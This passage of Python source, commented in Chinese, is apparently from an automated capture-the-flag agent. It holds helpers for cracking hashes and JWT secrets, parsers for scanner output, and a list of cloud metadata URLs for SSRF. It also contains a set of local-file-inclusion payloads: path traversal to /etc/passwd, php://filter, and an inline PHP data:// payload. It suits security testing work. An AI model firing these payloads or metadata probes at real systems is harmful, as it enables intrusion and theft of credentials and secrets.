    行首切起（用正则的 start，不是字面量 find——后者与带 rc 的形状
    对不上，会把哨兵行本身留在正文里）。
    """
    m = re.search(re.escape(marker) + r"(-?\d+)__END__", text)
    if not m:
        return text, None
    body = text[:m.start()].rstrip("\n")
    return body, int(m.group(1))


def _b64url_json(part: str):
    """base64url -> dict（补 padding；解不出就 None）。"""
    import base64
    s = str(part or "").strip()
    s = re.sub(r"[-_]", lambda m: "+" if m.group() == "-" else "/", s)
    s += "=" * (-len(s) % 4)
    try:
        raw = base64.b64decode(s, validate=False)
        doc = json.loads(raw.decode("utf-8", "replace"))
    except (ValueError, TypeError, UnicodeDecodeError):
        return None
    return doc if isinstance(doc, dict) else {"_": doc}


def _fmt_ts(v) -> str:
    try:
        return time.strftime("%Y-%m-%d %H:%M:%S", time.gmtime(float(v)))
    except (TypeError, ValueError, OSError):
        return str(v)


# hashcat 模式号：探针在镜像里逐个验真过（0/100/1400/1700/1000/3000/
# 500/1500/3200/1800/7400/1600 都在 --help 里）。验不动的家族宁可不列——
# 列错一个模式号，爆破会"成功"地跑出满屏乱码，比直接说认不出更费步数。
_HASH_MODES = (
    (32, "MD5", "md5", 0),
    (40, "SHA-1", "sha1", 100),
    (64, "SHA-256", "sha256", 1400),
    (128, "SHA-512", "sha512", 1700),
)

# format 名 -> hashcat 模式号（探针验真的那些）。
_FMT_TO_MODE = {"md5": 0, "sha1": 100, "sha256": 1400, "sha512": 1700,
                "ntlm": 1000, "bcrypt": 3200, "md5crypt": 500,
                "sha512crypt": 1800, "sha256crypt": 7400, "lm": 3000}

# 探针验真（john 1.9.0 是 CLASSIC，不是 jumbo）：只有
# descrypt/bsdicrypt/md5crypt/bcrypt/LM/AFS/tripcode/crypt——**没有**
# raw MD5/SHA，`--format=md5` 直接报 unknown format。于是引擎按形状分：
# crypt 形状走 john；裸哈希走 hashcat（PoCL CPU 能跑，免 --force）。
_JOHN_FMTS = ("bcrypt", "md5crypt")


def _crack_engine(fmt: str) -> tuple:
    """format 名 -> (引擎, 参数)。"" = 两边都打不动，调用方说人话。"""
    if fmt in _JOHN_FMTS:
        return ("john", fmt)
    mode = _FMT_TO_MODE.get(fmt)
    if mode is not None:          # 模式号 0（MD5）是假值——不能用 truthiness
        return ("hashcat", mode)
    return ("", "")


def _shape(d: str) -> str:
    """哈希的字符集形状（人话）：hex / bcrypt / crypt / other。"""
    if re.fullmatch(r"[0-9a-fA-F]+", d):
        return "hex"
    if d.startswith(("$2y$", "$2b$", "$2a$")):
        return "bcrypt"
    if d.startswith(("$1$", "$5$", "$6$", "$y$")):
        return "crypt"
    return "other"


def _guess_hash_types(d: str) -> list:
    """长度 + 字符集 -> [(名字, john format)]。

    hashid 不在镜像里，所以这层自己认。刻意只认"无歧义"的形状：
    32 位 hex 既可能是 MD5 也可能是 MD4/NTLM 的一部分，但爆破时三个
    format 一起试的代价是一次 john 调用，所以宁可多列两个候选。
    """
    shape = _shape(d)
    if shape == "bcrypt":
        return [("bcrypt", "bcrypt")]
    if shape == "crypt":
        return [("md5crypt", "md5crypt"), ("sha512crypt", "sha512crypt")]
    if shape != "hex":
        return []
    n = len(d)
    out = []
    for length, name, fmt, _mode in _HASH_MODES:
        if n == length:
            out.append((name, fmt))
    if n == 32 and not any(f == "ntlm" for _, f in out):
        out.append(("NTLM/LM (32 hex)", "ntlm"))
    if n == 16:
        out.append(("MD4/DESMedium?", "md4"))
    return out or [("unknown hex", "dynamic")]


def _john_pot_keys() -> set:
    """~/.john/john.pot 里已有的键（用来判"这条是本轮破出来的"）。"""
    path = os.path.join(os.path.expanduser("~"), ".john", "john.pot")
    try:
        with open(path, encoding="utf-8", errors="replace") as fh:
            return {ln.split(":")[0] for ln in fh if ":" in ln}
    except OSError:
        return set()


def _hs_crack(token: str, secret: str, wordlist: str, ex) -> str:
    """HS256 签名验密钥：给定 secret 先试，再拿字典试（hmac 手写，零依赖）。"""
    import base64
    import hmac
    parts = token.split(".")
    if len(parts) < 3:
        return ""
    signing = f"{parts[0]}.{parts[1]}".encode("utf-8")

    def b64d(s: str) -> bytes:
        s = re.sub(r"[-_]", lambda m: "+" if m.group() == "-" else "/", s)
        s += "=" * (-len(s) % 4)
        try:
            return base64.b64decode(s)
        except (ValueError, TypeError):
            return b""

    want = b64d(parts[2])
    if secret:
        if hmac.compare_digest(hmac.new(str(secret).encode(), signing,
                                        hashlib.sha256).digest(), want):
            return str(secret) + " (given)"
    wl = ex._wordlist(wordlist) if hasattr(ex, "_wordlist") else ""
    if not wl:
        return ""
    try:
        with open(wl, encoding="utf-8", errors="replace") as fh:
            for line in fh:
                w = line.strip()
                if not w:
                    continue
                if hmac.compare_digest(
                        hmac.new(w.encode("utf-8", "replace"), signing,
                                 hashlib.sha256).digest(), want):
                    return w + " (from wordlist)"
    except OSError:
        return ""
    return ""


def _redis_args(sql: str) -> list:
    """redis 没有 SQL：把 `KEYS *` / `GET k` / `HGETALL h` 这样的行拆成 argv。"""
    toks = [t for t in re.split(r"\s+", (sql or "").strip()) if t]
    return toks or ["--help"]


def _parse_sqlmap(text: str) -> list:
    """sqlmap 输出 -> 值得看的行（去掉进度条与灌水印的部分）。

    sqlmap 一次吐几百行，其中大半是 `Parameter: id (#1)` / `Type: boolean-based`
    / `payload: ...` 这类过程行。模型要的是**结论**：拿到了什么库、什么表、
    什么列、当前用户是不是 DBA。这里按标记行筛，宁少勿多。
    """
    keep = ("Database:", "Static entry", "Session:", "Title:",
            "web server operating system", "web application technology",
            "back-end DBMS", "current user", "current database",
            "is DBA", "Database:", "available databases",
            "the back-end DBMS", "Type:", "Parameter:",
            "sqlmap identified", "fetched:", "Title;", "MySQL", "PostgreSQL",
            "SQLite", "Microsoft SQL Server", "Schema:")
    out: list = []
    for raw in (text or "").splitlines():
        line = raw.rstrip()
        s = line.strip()
        if not s or s.startswith("--- ") or s.startswith("exit="):
            continue
        if s.startswith("[") and "]" in s[:12]:
            continue                       # [INFO] / [WARNING] 进度行
        low = s.lower()
        if any(k.lower() in low for k in keep):
            out.append(s[:200])
    # 去重但保序：sqlmap 会把同一行打两遍（过程 + 汇总）
    seen: set = set()
    uniq: list = []
    for line in out:
        if line in seen:
            continue
        seen.add(line)
        uniq.append(line)
    return uniq[:120]


def _cve_hits(entries: list, text: str, pat_hit) -> list:
    """指纹命中（与 tools.cve_match 同一套判据，抽出来共用）。"""
    low = (text or "").lower()
    hits = []
    for e in entries:
        if not isinstance(e, dict):
            continue
        if any(pat_hit(low, str(p)) for p in (e.get("patterns") or [])):
            hits.append(e)
    return hits


def _pat_hit(low: str, pat: str) -> bool:
    """tools.ToolExecutor._pat_hit 的等价实现（封装层单独可用）。"""
    p = (pat or "").lower()
    if not p:
        return False
    esc = re.escape(p)
    pre = r"(?<![a-z0-9])"
    post = r"(?![a-z0-9])" if p[-1].isalnum() else ""
    return re.search(pre + esc + post, low) is not None


def _summarise_http(res: str) -> str:
    """http 工具的长输出压成一行状态 + 正文摘要。"""
    res = res or ""
    m = re.search(r"status=(\d+)\s+time=([\d.]+)s", res)
    head = (f"{m.group(1)} in {m.group(2)}s" if m
            else (res.strip().splitlines()[0][:120] if res.strip() else "no reply"))
    body = ""
    if "--- body" in res:
        body = res.split("--- body", 1)[1]
        body = re.sub(r"^\s*\(\d+ bytes\)\s*", "", body).strip()
    body = re.sub(r"\s+", " ", body)[:300]
    return f"{head}\n      body: {body}" if body else head


def _hit_host(session: str) -> str:
    """从 session 里猜一个靶机地址（listen 的提示语用）。"""
    s = str(session or "")
    m = re.search(r"(\d{1,3}(?:\.\d{1,3}){3})", s)
    return m.group(1) if m else "TARGET"


# --------------------------------------------------------------- 解析器
# 全部是纯函数：不碰进程、不碰网络，tests 可以直接喂样例输出。
# 这批改动的最大风险不是"跑不起来"，而是"跑起来了但解析出空的"——
# 上游一升版、输出格式一变，封装层就静默退化成空清单。

_SEV_RANK = {"critical": 0, "high": 1, "medium": 2, "low": 3, "info": 4,
             "unknown": 5}


def _norm_ext(ext: str) -> str:
    """`.php,.html` / `php html` / `php` -> `php,html`（ffuf/gobuster 同形状）。"""
    parts = [p.strip().lstrip(".").lower()
             for p in re.split(r"[,\s]+", str(ext or "")) if p.strip()]
    return ",".join(dict.fromkeys(parts))


def _host_only(url: str) -> str:
    """`http://10.0.0.5:8080/x` -> `10.0.0.5`（nmap 只认主机）。"""
    s = str(url or "").strip()
    s = re.sub(r"^[a-z]+://", "", s, flags=re.I)
    s = s.split("/")[0].split("?")[0]
    return s.split("@")[-1].split(":")[0] or s


def _parse_ffuf(text: str) -> list:
    """ffuf 输出 -> [(path, status, size)]。认三种形状：

    1. 真 CSV（探针验真：`-of csv` 配 `-o 文件` 才生效）——表头是
       `FUZZ,url,redirectlocation,position,status_code,content_length,…`，
       按列名取，路径用 url 列（FUZZ 列只是字典词，不是路径）。
    2. 位置 CSV `path,status,size`（上游改列时的兜底）。
    3. 不带 -o 的表格形态（`word [Status: 200, Size: 12]`）。
    """
    out: list = []
    seen: set = set()
    cols: list | None = None
    for raw in (text or "").splitlines():
        line = raw.strip()
        if not line or line.startswith("#") or line.startswith("exit="):
            continue
        if line.startswith("--- "):
            continue
        if cols is None and line.split(",", 1)[0].strip().lower() == "fuzz":
            cols = [c.strip().lower() for c in line.split(",")]
            continue
        if cols is not None:
            vals = line.split(",")

            def col(name: str, default: str = "") -> str:
                try:
                    i = cols.index(name)
                    return vals[i].strip() if i < len(vals) else default
                except ValueError:
                    return default
            fuzz = col("fuzz")
            path = col("url") or ("/" + fuzz if fuzz else "")
            if not path:
                continue
            try:
                status = int(col("status_code") or 0)
                size = int(col("content_length") or 0)
            except ValueError:
                continue
        else:
            m = re.match(r"^(\S+),(\d{3}),(\d+)", line)
            if m:
                path, status, size = m.group(1), int(m.group(2)), int(m.group(3))
            else:
                m2 = re.match(r"^(/\S*|\S+)\s+\[Status:\s*(\d{3}).*?Size:\s*(\d+)",
                              line)
                if not m2:
                    continue
                path, status, size = (m2.group(1), int(m2.group(2)),
                                      int(m2.group(3)))
        if path in seen:
            continue
        seen.add(path)
        out.append((path, status, size))
    return out


def _parse_gobuster(text: str) -> list:
    """gobuster dir 输出 -> [(path, status, size)]（`/x  (Status: 200) [Size: 12]`）。"""
    out: list = []
    seen: set = set()
    for raw in (text or "").splitlines():
        line = raw.strip()
        m = re.match(r"^(/\S*)\s+\(Status:\s*(\d{3})\)"
                     r"(?:\s+\[Size:\s*(\d+)\])?", line)
        if not m:
            continue
        path, status = m.group(1), int(m.group(2))
        size = int(m.group(3)) if m.group(3) else 0
        if path in seen:
            continue
        seen.add(path)
        out.append((path, status, size))
    return out


def _parse_nuclei(text: str) -> list:
    """nuclei -json 的行流 -> [(severity, template-id, name, matched-at)]。

    `-silent` 关掉进度条但每行仍是一条 JSON；解析不了一行就跳过（上游改
    字段名时退化成"没命中"，而不是抛异常炸掉整轮）。
    """
    out: list = []
    for raw in (text or "").splitlines():
        line = raw.strip()
        if not line.startswith("{"):
            continue
        try:
            doc = json.loads(line)
        except ValueError:
            continue
        if not isinstance(doc, dict):
            continue
        info = doc.get("info") or {}
        if not isinstance(info, dict):
            info = {}
        out.append((
            str(info.get("severity") or doc.get("severity") or ""),
            str(doc.get("template-id") or doc.get("templateID")
                or doc.get("type") or ""),
            str(info.get("name") or doc.get("matcher-name") or ""),
            str(doc.get("matched-at") or doc.get("host") or ""),
        ))
    return out


def _parse_nmap_grepable(text: str) -> list:
    """nmap -oG 的 grepable 形状 -> [(port, state, service, version)]。

    探针验真（nmap 7.93）：`-oG` 的行是
    `Host: 1.2.3.4 (…)  Ports: 22/open/tcp//ssh//OpenSSH 7.4/, 80/open/tcp//http//…`
    ——**不是**普通模式的 `22/tcp open ssh`。每条端口 spec 以 `//` 分段：
    `端口/状态/协议` + 服务 + 版本（-sV 时）。早先这里按普通模式写正则，
    对 grepable 一条都匹配不上——"跑起来了但解析出空的"的活例子。
    """
    out: list = []
    for raw in (text or "").splitlines():
        if "Ports:" not in raw:
            continue
        tail = raw.split("Ports:", 1)[1]
        for spec in tail.split(","):
            parts = spec.strip().split("//")
            if not parts:
                continue
            m = re.match(r"^(\d+)/(\w+)/(\w+)$", parts[0].strip())
            if not m:
                continue
            port, state, proto = int(m.group(1)), m.group(2), m.group(3)
            # grepable 的字段以 `/` 收尾（`ssh//OpenSSH 7.4/`），服务名与
            # 版本号都不该带这个尾巴——报表里它只是脏字。
            svc = (parts[1].strip().rstrip("/") if len(parts) > 1 else "")
            ver = (parts[2].strip().rstrip("/") if len(parts) > 2 else "")
            out.append((port, state, svc or proto, ver))
    out.sort(key=lambda r: r[0])
    return out


# ------------------------------------------------------- 第八十一轮：小工具
# 与 agent.FLAG_RE 同语义（toolext 不 import agent——保持单向依赖）。
_FLAG_RE = re.compile(r"\b\w{1,20}\{[^{}\n]{1,300}\}")

# ssrf_meta 的元数据源（按命中概率排；GCP 要那个头才给货）。
_META_SOURCES = (
    ("aws-169", "http://169.254.169.254/latest/meta-data/", None),
    ("aws-userdata", "http://169.254.169.254/latest/user-data/", None),
    ("aliyun", "http://100.100.100.200/latest/meta-data/", None),
    ("gcp", "http://metadata.google.internal/computeMetadata/v1/",
     {"Metadata-Flavor": "Google"}),
)


def _decode_body(raw: bytes, ctype: str) -> str:
    cs = "utf-8"
    m = re.search(r"charset=([\w-]+)", ctype or "", re.I)
    if m:
        cs = m.group(1)
    try:
        return raw.decode(cs, "replace")
    except (LookupError, TypeError, ValueError):
        return raw.decode("utf-8", "replace")


def _http_get(url: str, timeout: int = 8,
              headers: dict | None = None) -> tuple:
    """永不抛的单发 GET -> (status, headers, body)。status 0 = 连接级失败。

    不复用 self.http：那位的输出是给模型读的排版块（headers/body 分节、
    截断），这里要的是可解析的原始三件套。40x/50x 也当答案收（HTTPError）。
    """
    req = urllib.request.Request(url, headers=dict(headers or {}), method="GET")
    req.add_header("User-Agent", "Mozilla/5.0 (qzz-agent)")
    try:
        with urllib.request.urlopen(req, timeout=max(1, int(timeout))) as r:
            raw = r.read(400_000)
            hdrs = ({k.lower(): v for k, v in r.headers.items()}
                    if r.headers else {})
            return (int(getattr(r, "status", 0) or 0), hdrs,
                    _decode_body(raw, hdrs.get("content-type", "")))
    except urllib.error.HTTPError as e:
        try:
            raw = e.read(400_000)
        except Exception:                                   # noqa: BLE001
            raw = b""
        hdrs = ({k.lower(): v for k, v in e.headers.items()}
                if e.headers else {})
        return (int(e.code or 0), hdrs,
                _decode_body(raw, hdrs.get("content-type", "")))
    except Exception:                                       # noqa: BLE001
        return 0, {}, ""                                    # URLError/超时/垃圾 URL


def _url_set_query(url: str, key: str, value: str) -> str:
    """把 URL 某个 query 键的值换成 value（键不存在则追加）。"""
    sp = urllib.parse.urlsplit(url)
    try:
        pairs = urllib.parse.parse_qsl(sp.query, keep_blank_values=True)
    except ValueError:
        pairs = []
    out = [(k, value) if k == key else (k, v) for k, v in pairs]
    if not any(k == key for k, _ in pairs):
        out.append((key, value))
    q = urllib.parse.urlencode(out)
    return urllib.parse.urlunsplit((sp.scheme, sp.netloc, sp.path, q,
                                    sp.fragment))


def _lfi_payloads() -> list:
    """lfi_probe 的固定 payload 集（~38 条）：穿越深度 → 编码变体 →
    php://filter → 绝对路径。顺序即优先级，前 42 条请求内见分晓。"""
    out: list = []
    for n in range(1, 7):
        out.append("../" * n + "etc/passwd")
    for n in range(1, 4):
        out.append(".." + "%2f" * n + "etc/passwd")
    for n in range(1, 4):
        out.append("%2e%2e/" * n + "etc/passwd")
    for n in range(1, 3):
        out.append("....//" * n + "etc/passwd")
    for n in range(1, 3):
        out.append("%252e%252e%252f" * n + "etc/passwd")
    out += ["/etc/passwd", "/etc/hosts", "/proc/self/environ",
            "/proc/self/cmdline", "/flag", "/flag.txt",
            "/var/www/html/index.php", "/usr/share/nginx/html/index.php",
            "/app/app.py", "/config.php", "/index.php"]
    for res in ("index.php", "config.php", "flag.php", "flag.txt", "app.py",
                "settings.py", "db.php", "main.php", "../index.php",
                "../config.php", "../flag.txt"):
        out.append("php://filter/convert.base64-encode/resource=" + res)
    # 第八十三轮审计补边界：php://input（读 POST body）、data:// 内联
    # 内容（allow_url_include 开着就是稳）、cmdline 的 filter 读法。
    out += ["php://input",
            "data://text/plain,<?php echo 'qzz';?>",
            "data://text/plain;base64,QUJDREVG",
            "php://filter/convert.base64-encode/resource=/proc/self/cmdline"]
    return out


def _lfi_evidence(body: str, payload: str) -> str:
    """一次响应的证据判定：passwd 形状 / flag / filter base64 解码 / 空。"""
    body = body or ""
    m = _FLAG_RE.search(body)
    if m:
        return f"FLAG {m.group(0)}"
    if "root:" in body and ":0:0" in body:
        return "passwd shape (root:*:0:0…) — traversal works"
    if "php://filter" in payload:
        cand = re.sub(r"\s+", "", body)
        best = ""
        for mm in re.finditer(r"[A-Za-z0-9+/=]{24,}", cand):
            if len(mm.group(0)) > len(best):
                best = mm.group(0)
        if best:
            try:
                dec = base64.b64decode(
                    best + "=" * (-len(best) % 4)
                ).decode("utf-8", "replace")
            except (ValueError, TypeError):     # binascii.Error 是 ValueError  subclasses
                dec = ""
            if dec:
                fm = _FLAG_RE.search(dec)
                if ("<?php" in dec or fm or "root:" in dec
                        or "<html" in dec.lower()):
                    return ("filter decoded -> "
                            + (fm.group(0) + " | " if fm else "")
                            + dec[:160].replace("\n", " "))
    return ""


def _ext_out(res: str) -> str:
    """_ext_run 输出形状 -> stdout 部分（超时/无 stdout 给空串）。"""
    res = res or ""
    if res.startswith("(timed out"):
        return ""
    if "--- stdout ---\n" in res:
        return (res.split("--- stdout ---\n", 1)[1]
                .split("--- stderr ---", 1)[0])
    return ""


def _attr(attrs: str, name: str) -> str:
    """HTML 标签属性串里抠一个属性值（三种引号形状都认）。"""
    m = re.search(name + r"\s*=\s*(\"([^\"]*)\"|'([^']*)'|([^\s>]+))",
                  attrs or "", re.I)
    if not m:
        return ""
    return m.group(2) if m.group(2) is not None else (m.group(3) or m.group(4) or "")


_FORM_RE = re.compile(r"<form\b([^>]*)>(.*?)</form\b[^>]*>", re.I | re.S)
_FIELD_TAG_RE = re.compile(r"<(input|select|textarea|button)\b([^>]*)>", re.I)


def _parse_forms(html: str, base_url: str) -> list:
    """页面 -> [{method, action, fields[(name,type,value)], csrf[(n,v)]}]。

    正则而不是 HTMLParser：表单页就几十行标记，HTMLParser 的状态机回调
    在这儿是杀鸡用牛刀，且永不抛的语义自己兜得住（解析不出一张表 = 空列表）。
    """
    out: list = []
    for fm in _FORM_RE.finditer(html or ""):
        fattrs, inner = fm.group(1), fm.group(2)
        method = (_attr(fattrs, "method") or "get").strip().lower()
        action = _attr(fattrs, "action") or ""
        try:
            action = urllib.parse.urljoin(base_url, action) if action else base_url
        except ValueError:
            action = base_url
        fields: list = []
        csrf: list = []
        for tm in _FIELD_TAG_RE.finditer(inner):
            tag, tattrs = tm.group(1).lower(), tm.group(2)
            if tag == "input":
                itype = (_attr(tattrs, "type") or "text").strip().lower()
                if itype in ("submit", "button", "image"):
                    continue
                name = _attr(tattrs, "name")
                if not name:
                    continue
                val = _attr(tattrs, "value")
                if itype in ("checkbox", "radio") \
                        and not re.search(r"\bchecked\b", tattrs, re.I):
                    continue
                fields.append((name, itype, val))
                if itype == "hidden":
                    csrf.append((name, val))
            elif tag in ("select", "textarea"):
                name = _attr(tattrs, "name")
                if not name:
                    continue
                seg = inner[tm.end():]
                cut = seg.lower().find("</" + tag)
                seg = seg[:cut] if cut >= 0 else seg[:1500]
                val = ""
                if tag == "select":
                    om = re.search(r"<option\b([^>]*)>([^<]*)", seg, re.I)
                    if om:
                        val = _attr(om.group(1), "value") or om.group(2).strip()[:64]
                else:
                    val = seg.strip()[:64]
                fields.append((name, tag, val))
        out.append({"method": method, "action": action,
                    "fields": fields, "csrf": csrf})
    return out


def _sniff_magic(path: str) -> str:
    """文件头魔术字节 -> 人话类型名（file 命令缺失时的兜底）。"""
    try:
        with open(path, "rb") as fh:
            head = fh.read(16)
    except OSError:
        return "unreadable"
    if not head:
        return "empty file"
    if head.startswith(b"\x7fELF"):
        return "ELF"
    if head.startswith(b"MZ"):
        return "PE/MZ (exe/dll)"
    if head.startswith(b"\xca\xfe\xba\xbe"):
        return "cafebabe (Mach-O fat / Java class)"
    if head.startswith(b"\xcf\xfa\xed\xfe") or head.startswith(b"\xce\xfa\xed\xfe"):
        return "Mach-O"
    if head.startswith(b"PK\x03\x04"):
        return "zip container (jar/docx/xlsx?)"
    if head.startswith(b"\x1f\x8b"):
        return "gzip"
    if head.startswith(b"BZh"):
        return "bzip2"
    if head.startswith(b"\xfd7zXZ"):
        return "xz"
    if head.startswith(b"7z\xbc\xaf"):
        return "7z"
    if head.startswith(b"\x89PNG"):
        return "PNG"
    if head.startswith(b"\xff\xd8\xff"):
        return "JPEG"
    if head.startswith(b"GIF8"):
        return "GIF"
    if head.startswith(b"%PDF"):
        return "PDF"
    if head.startswith(b"Rar!\x1a\x07"):
        return "RAR"
    if len(head) >= 6 and head[4:6] == b"\r\n":
        return "Python bytecode (pyc)"
    if all(32 <= b < 127 or b in (9, 10, 13) for b in head):
        return "text/script (ascii)"
    return "unknown binary"
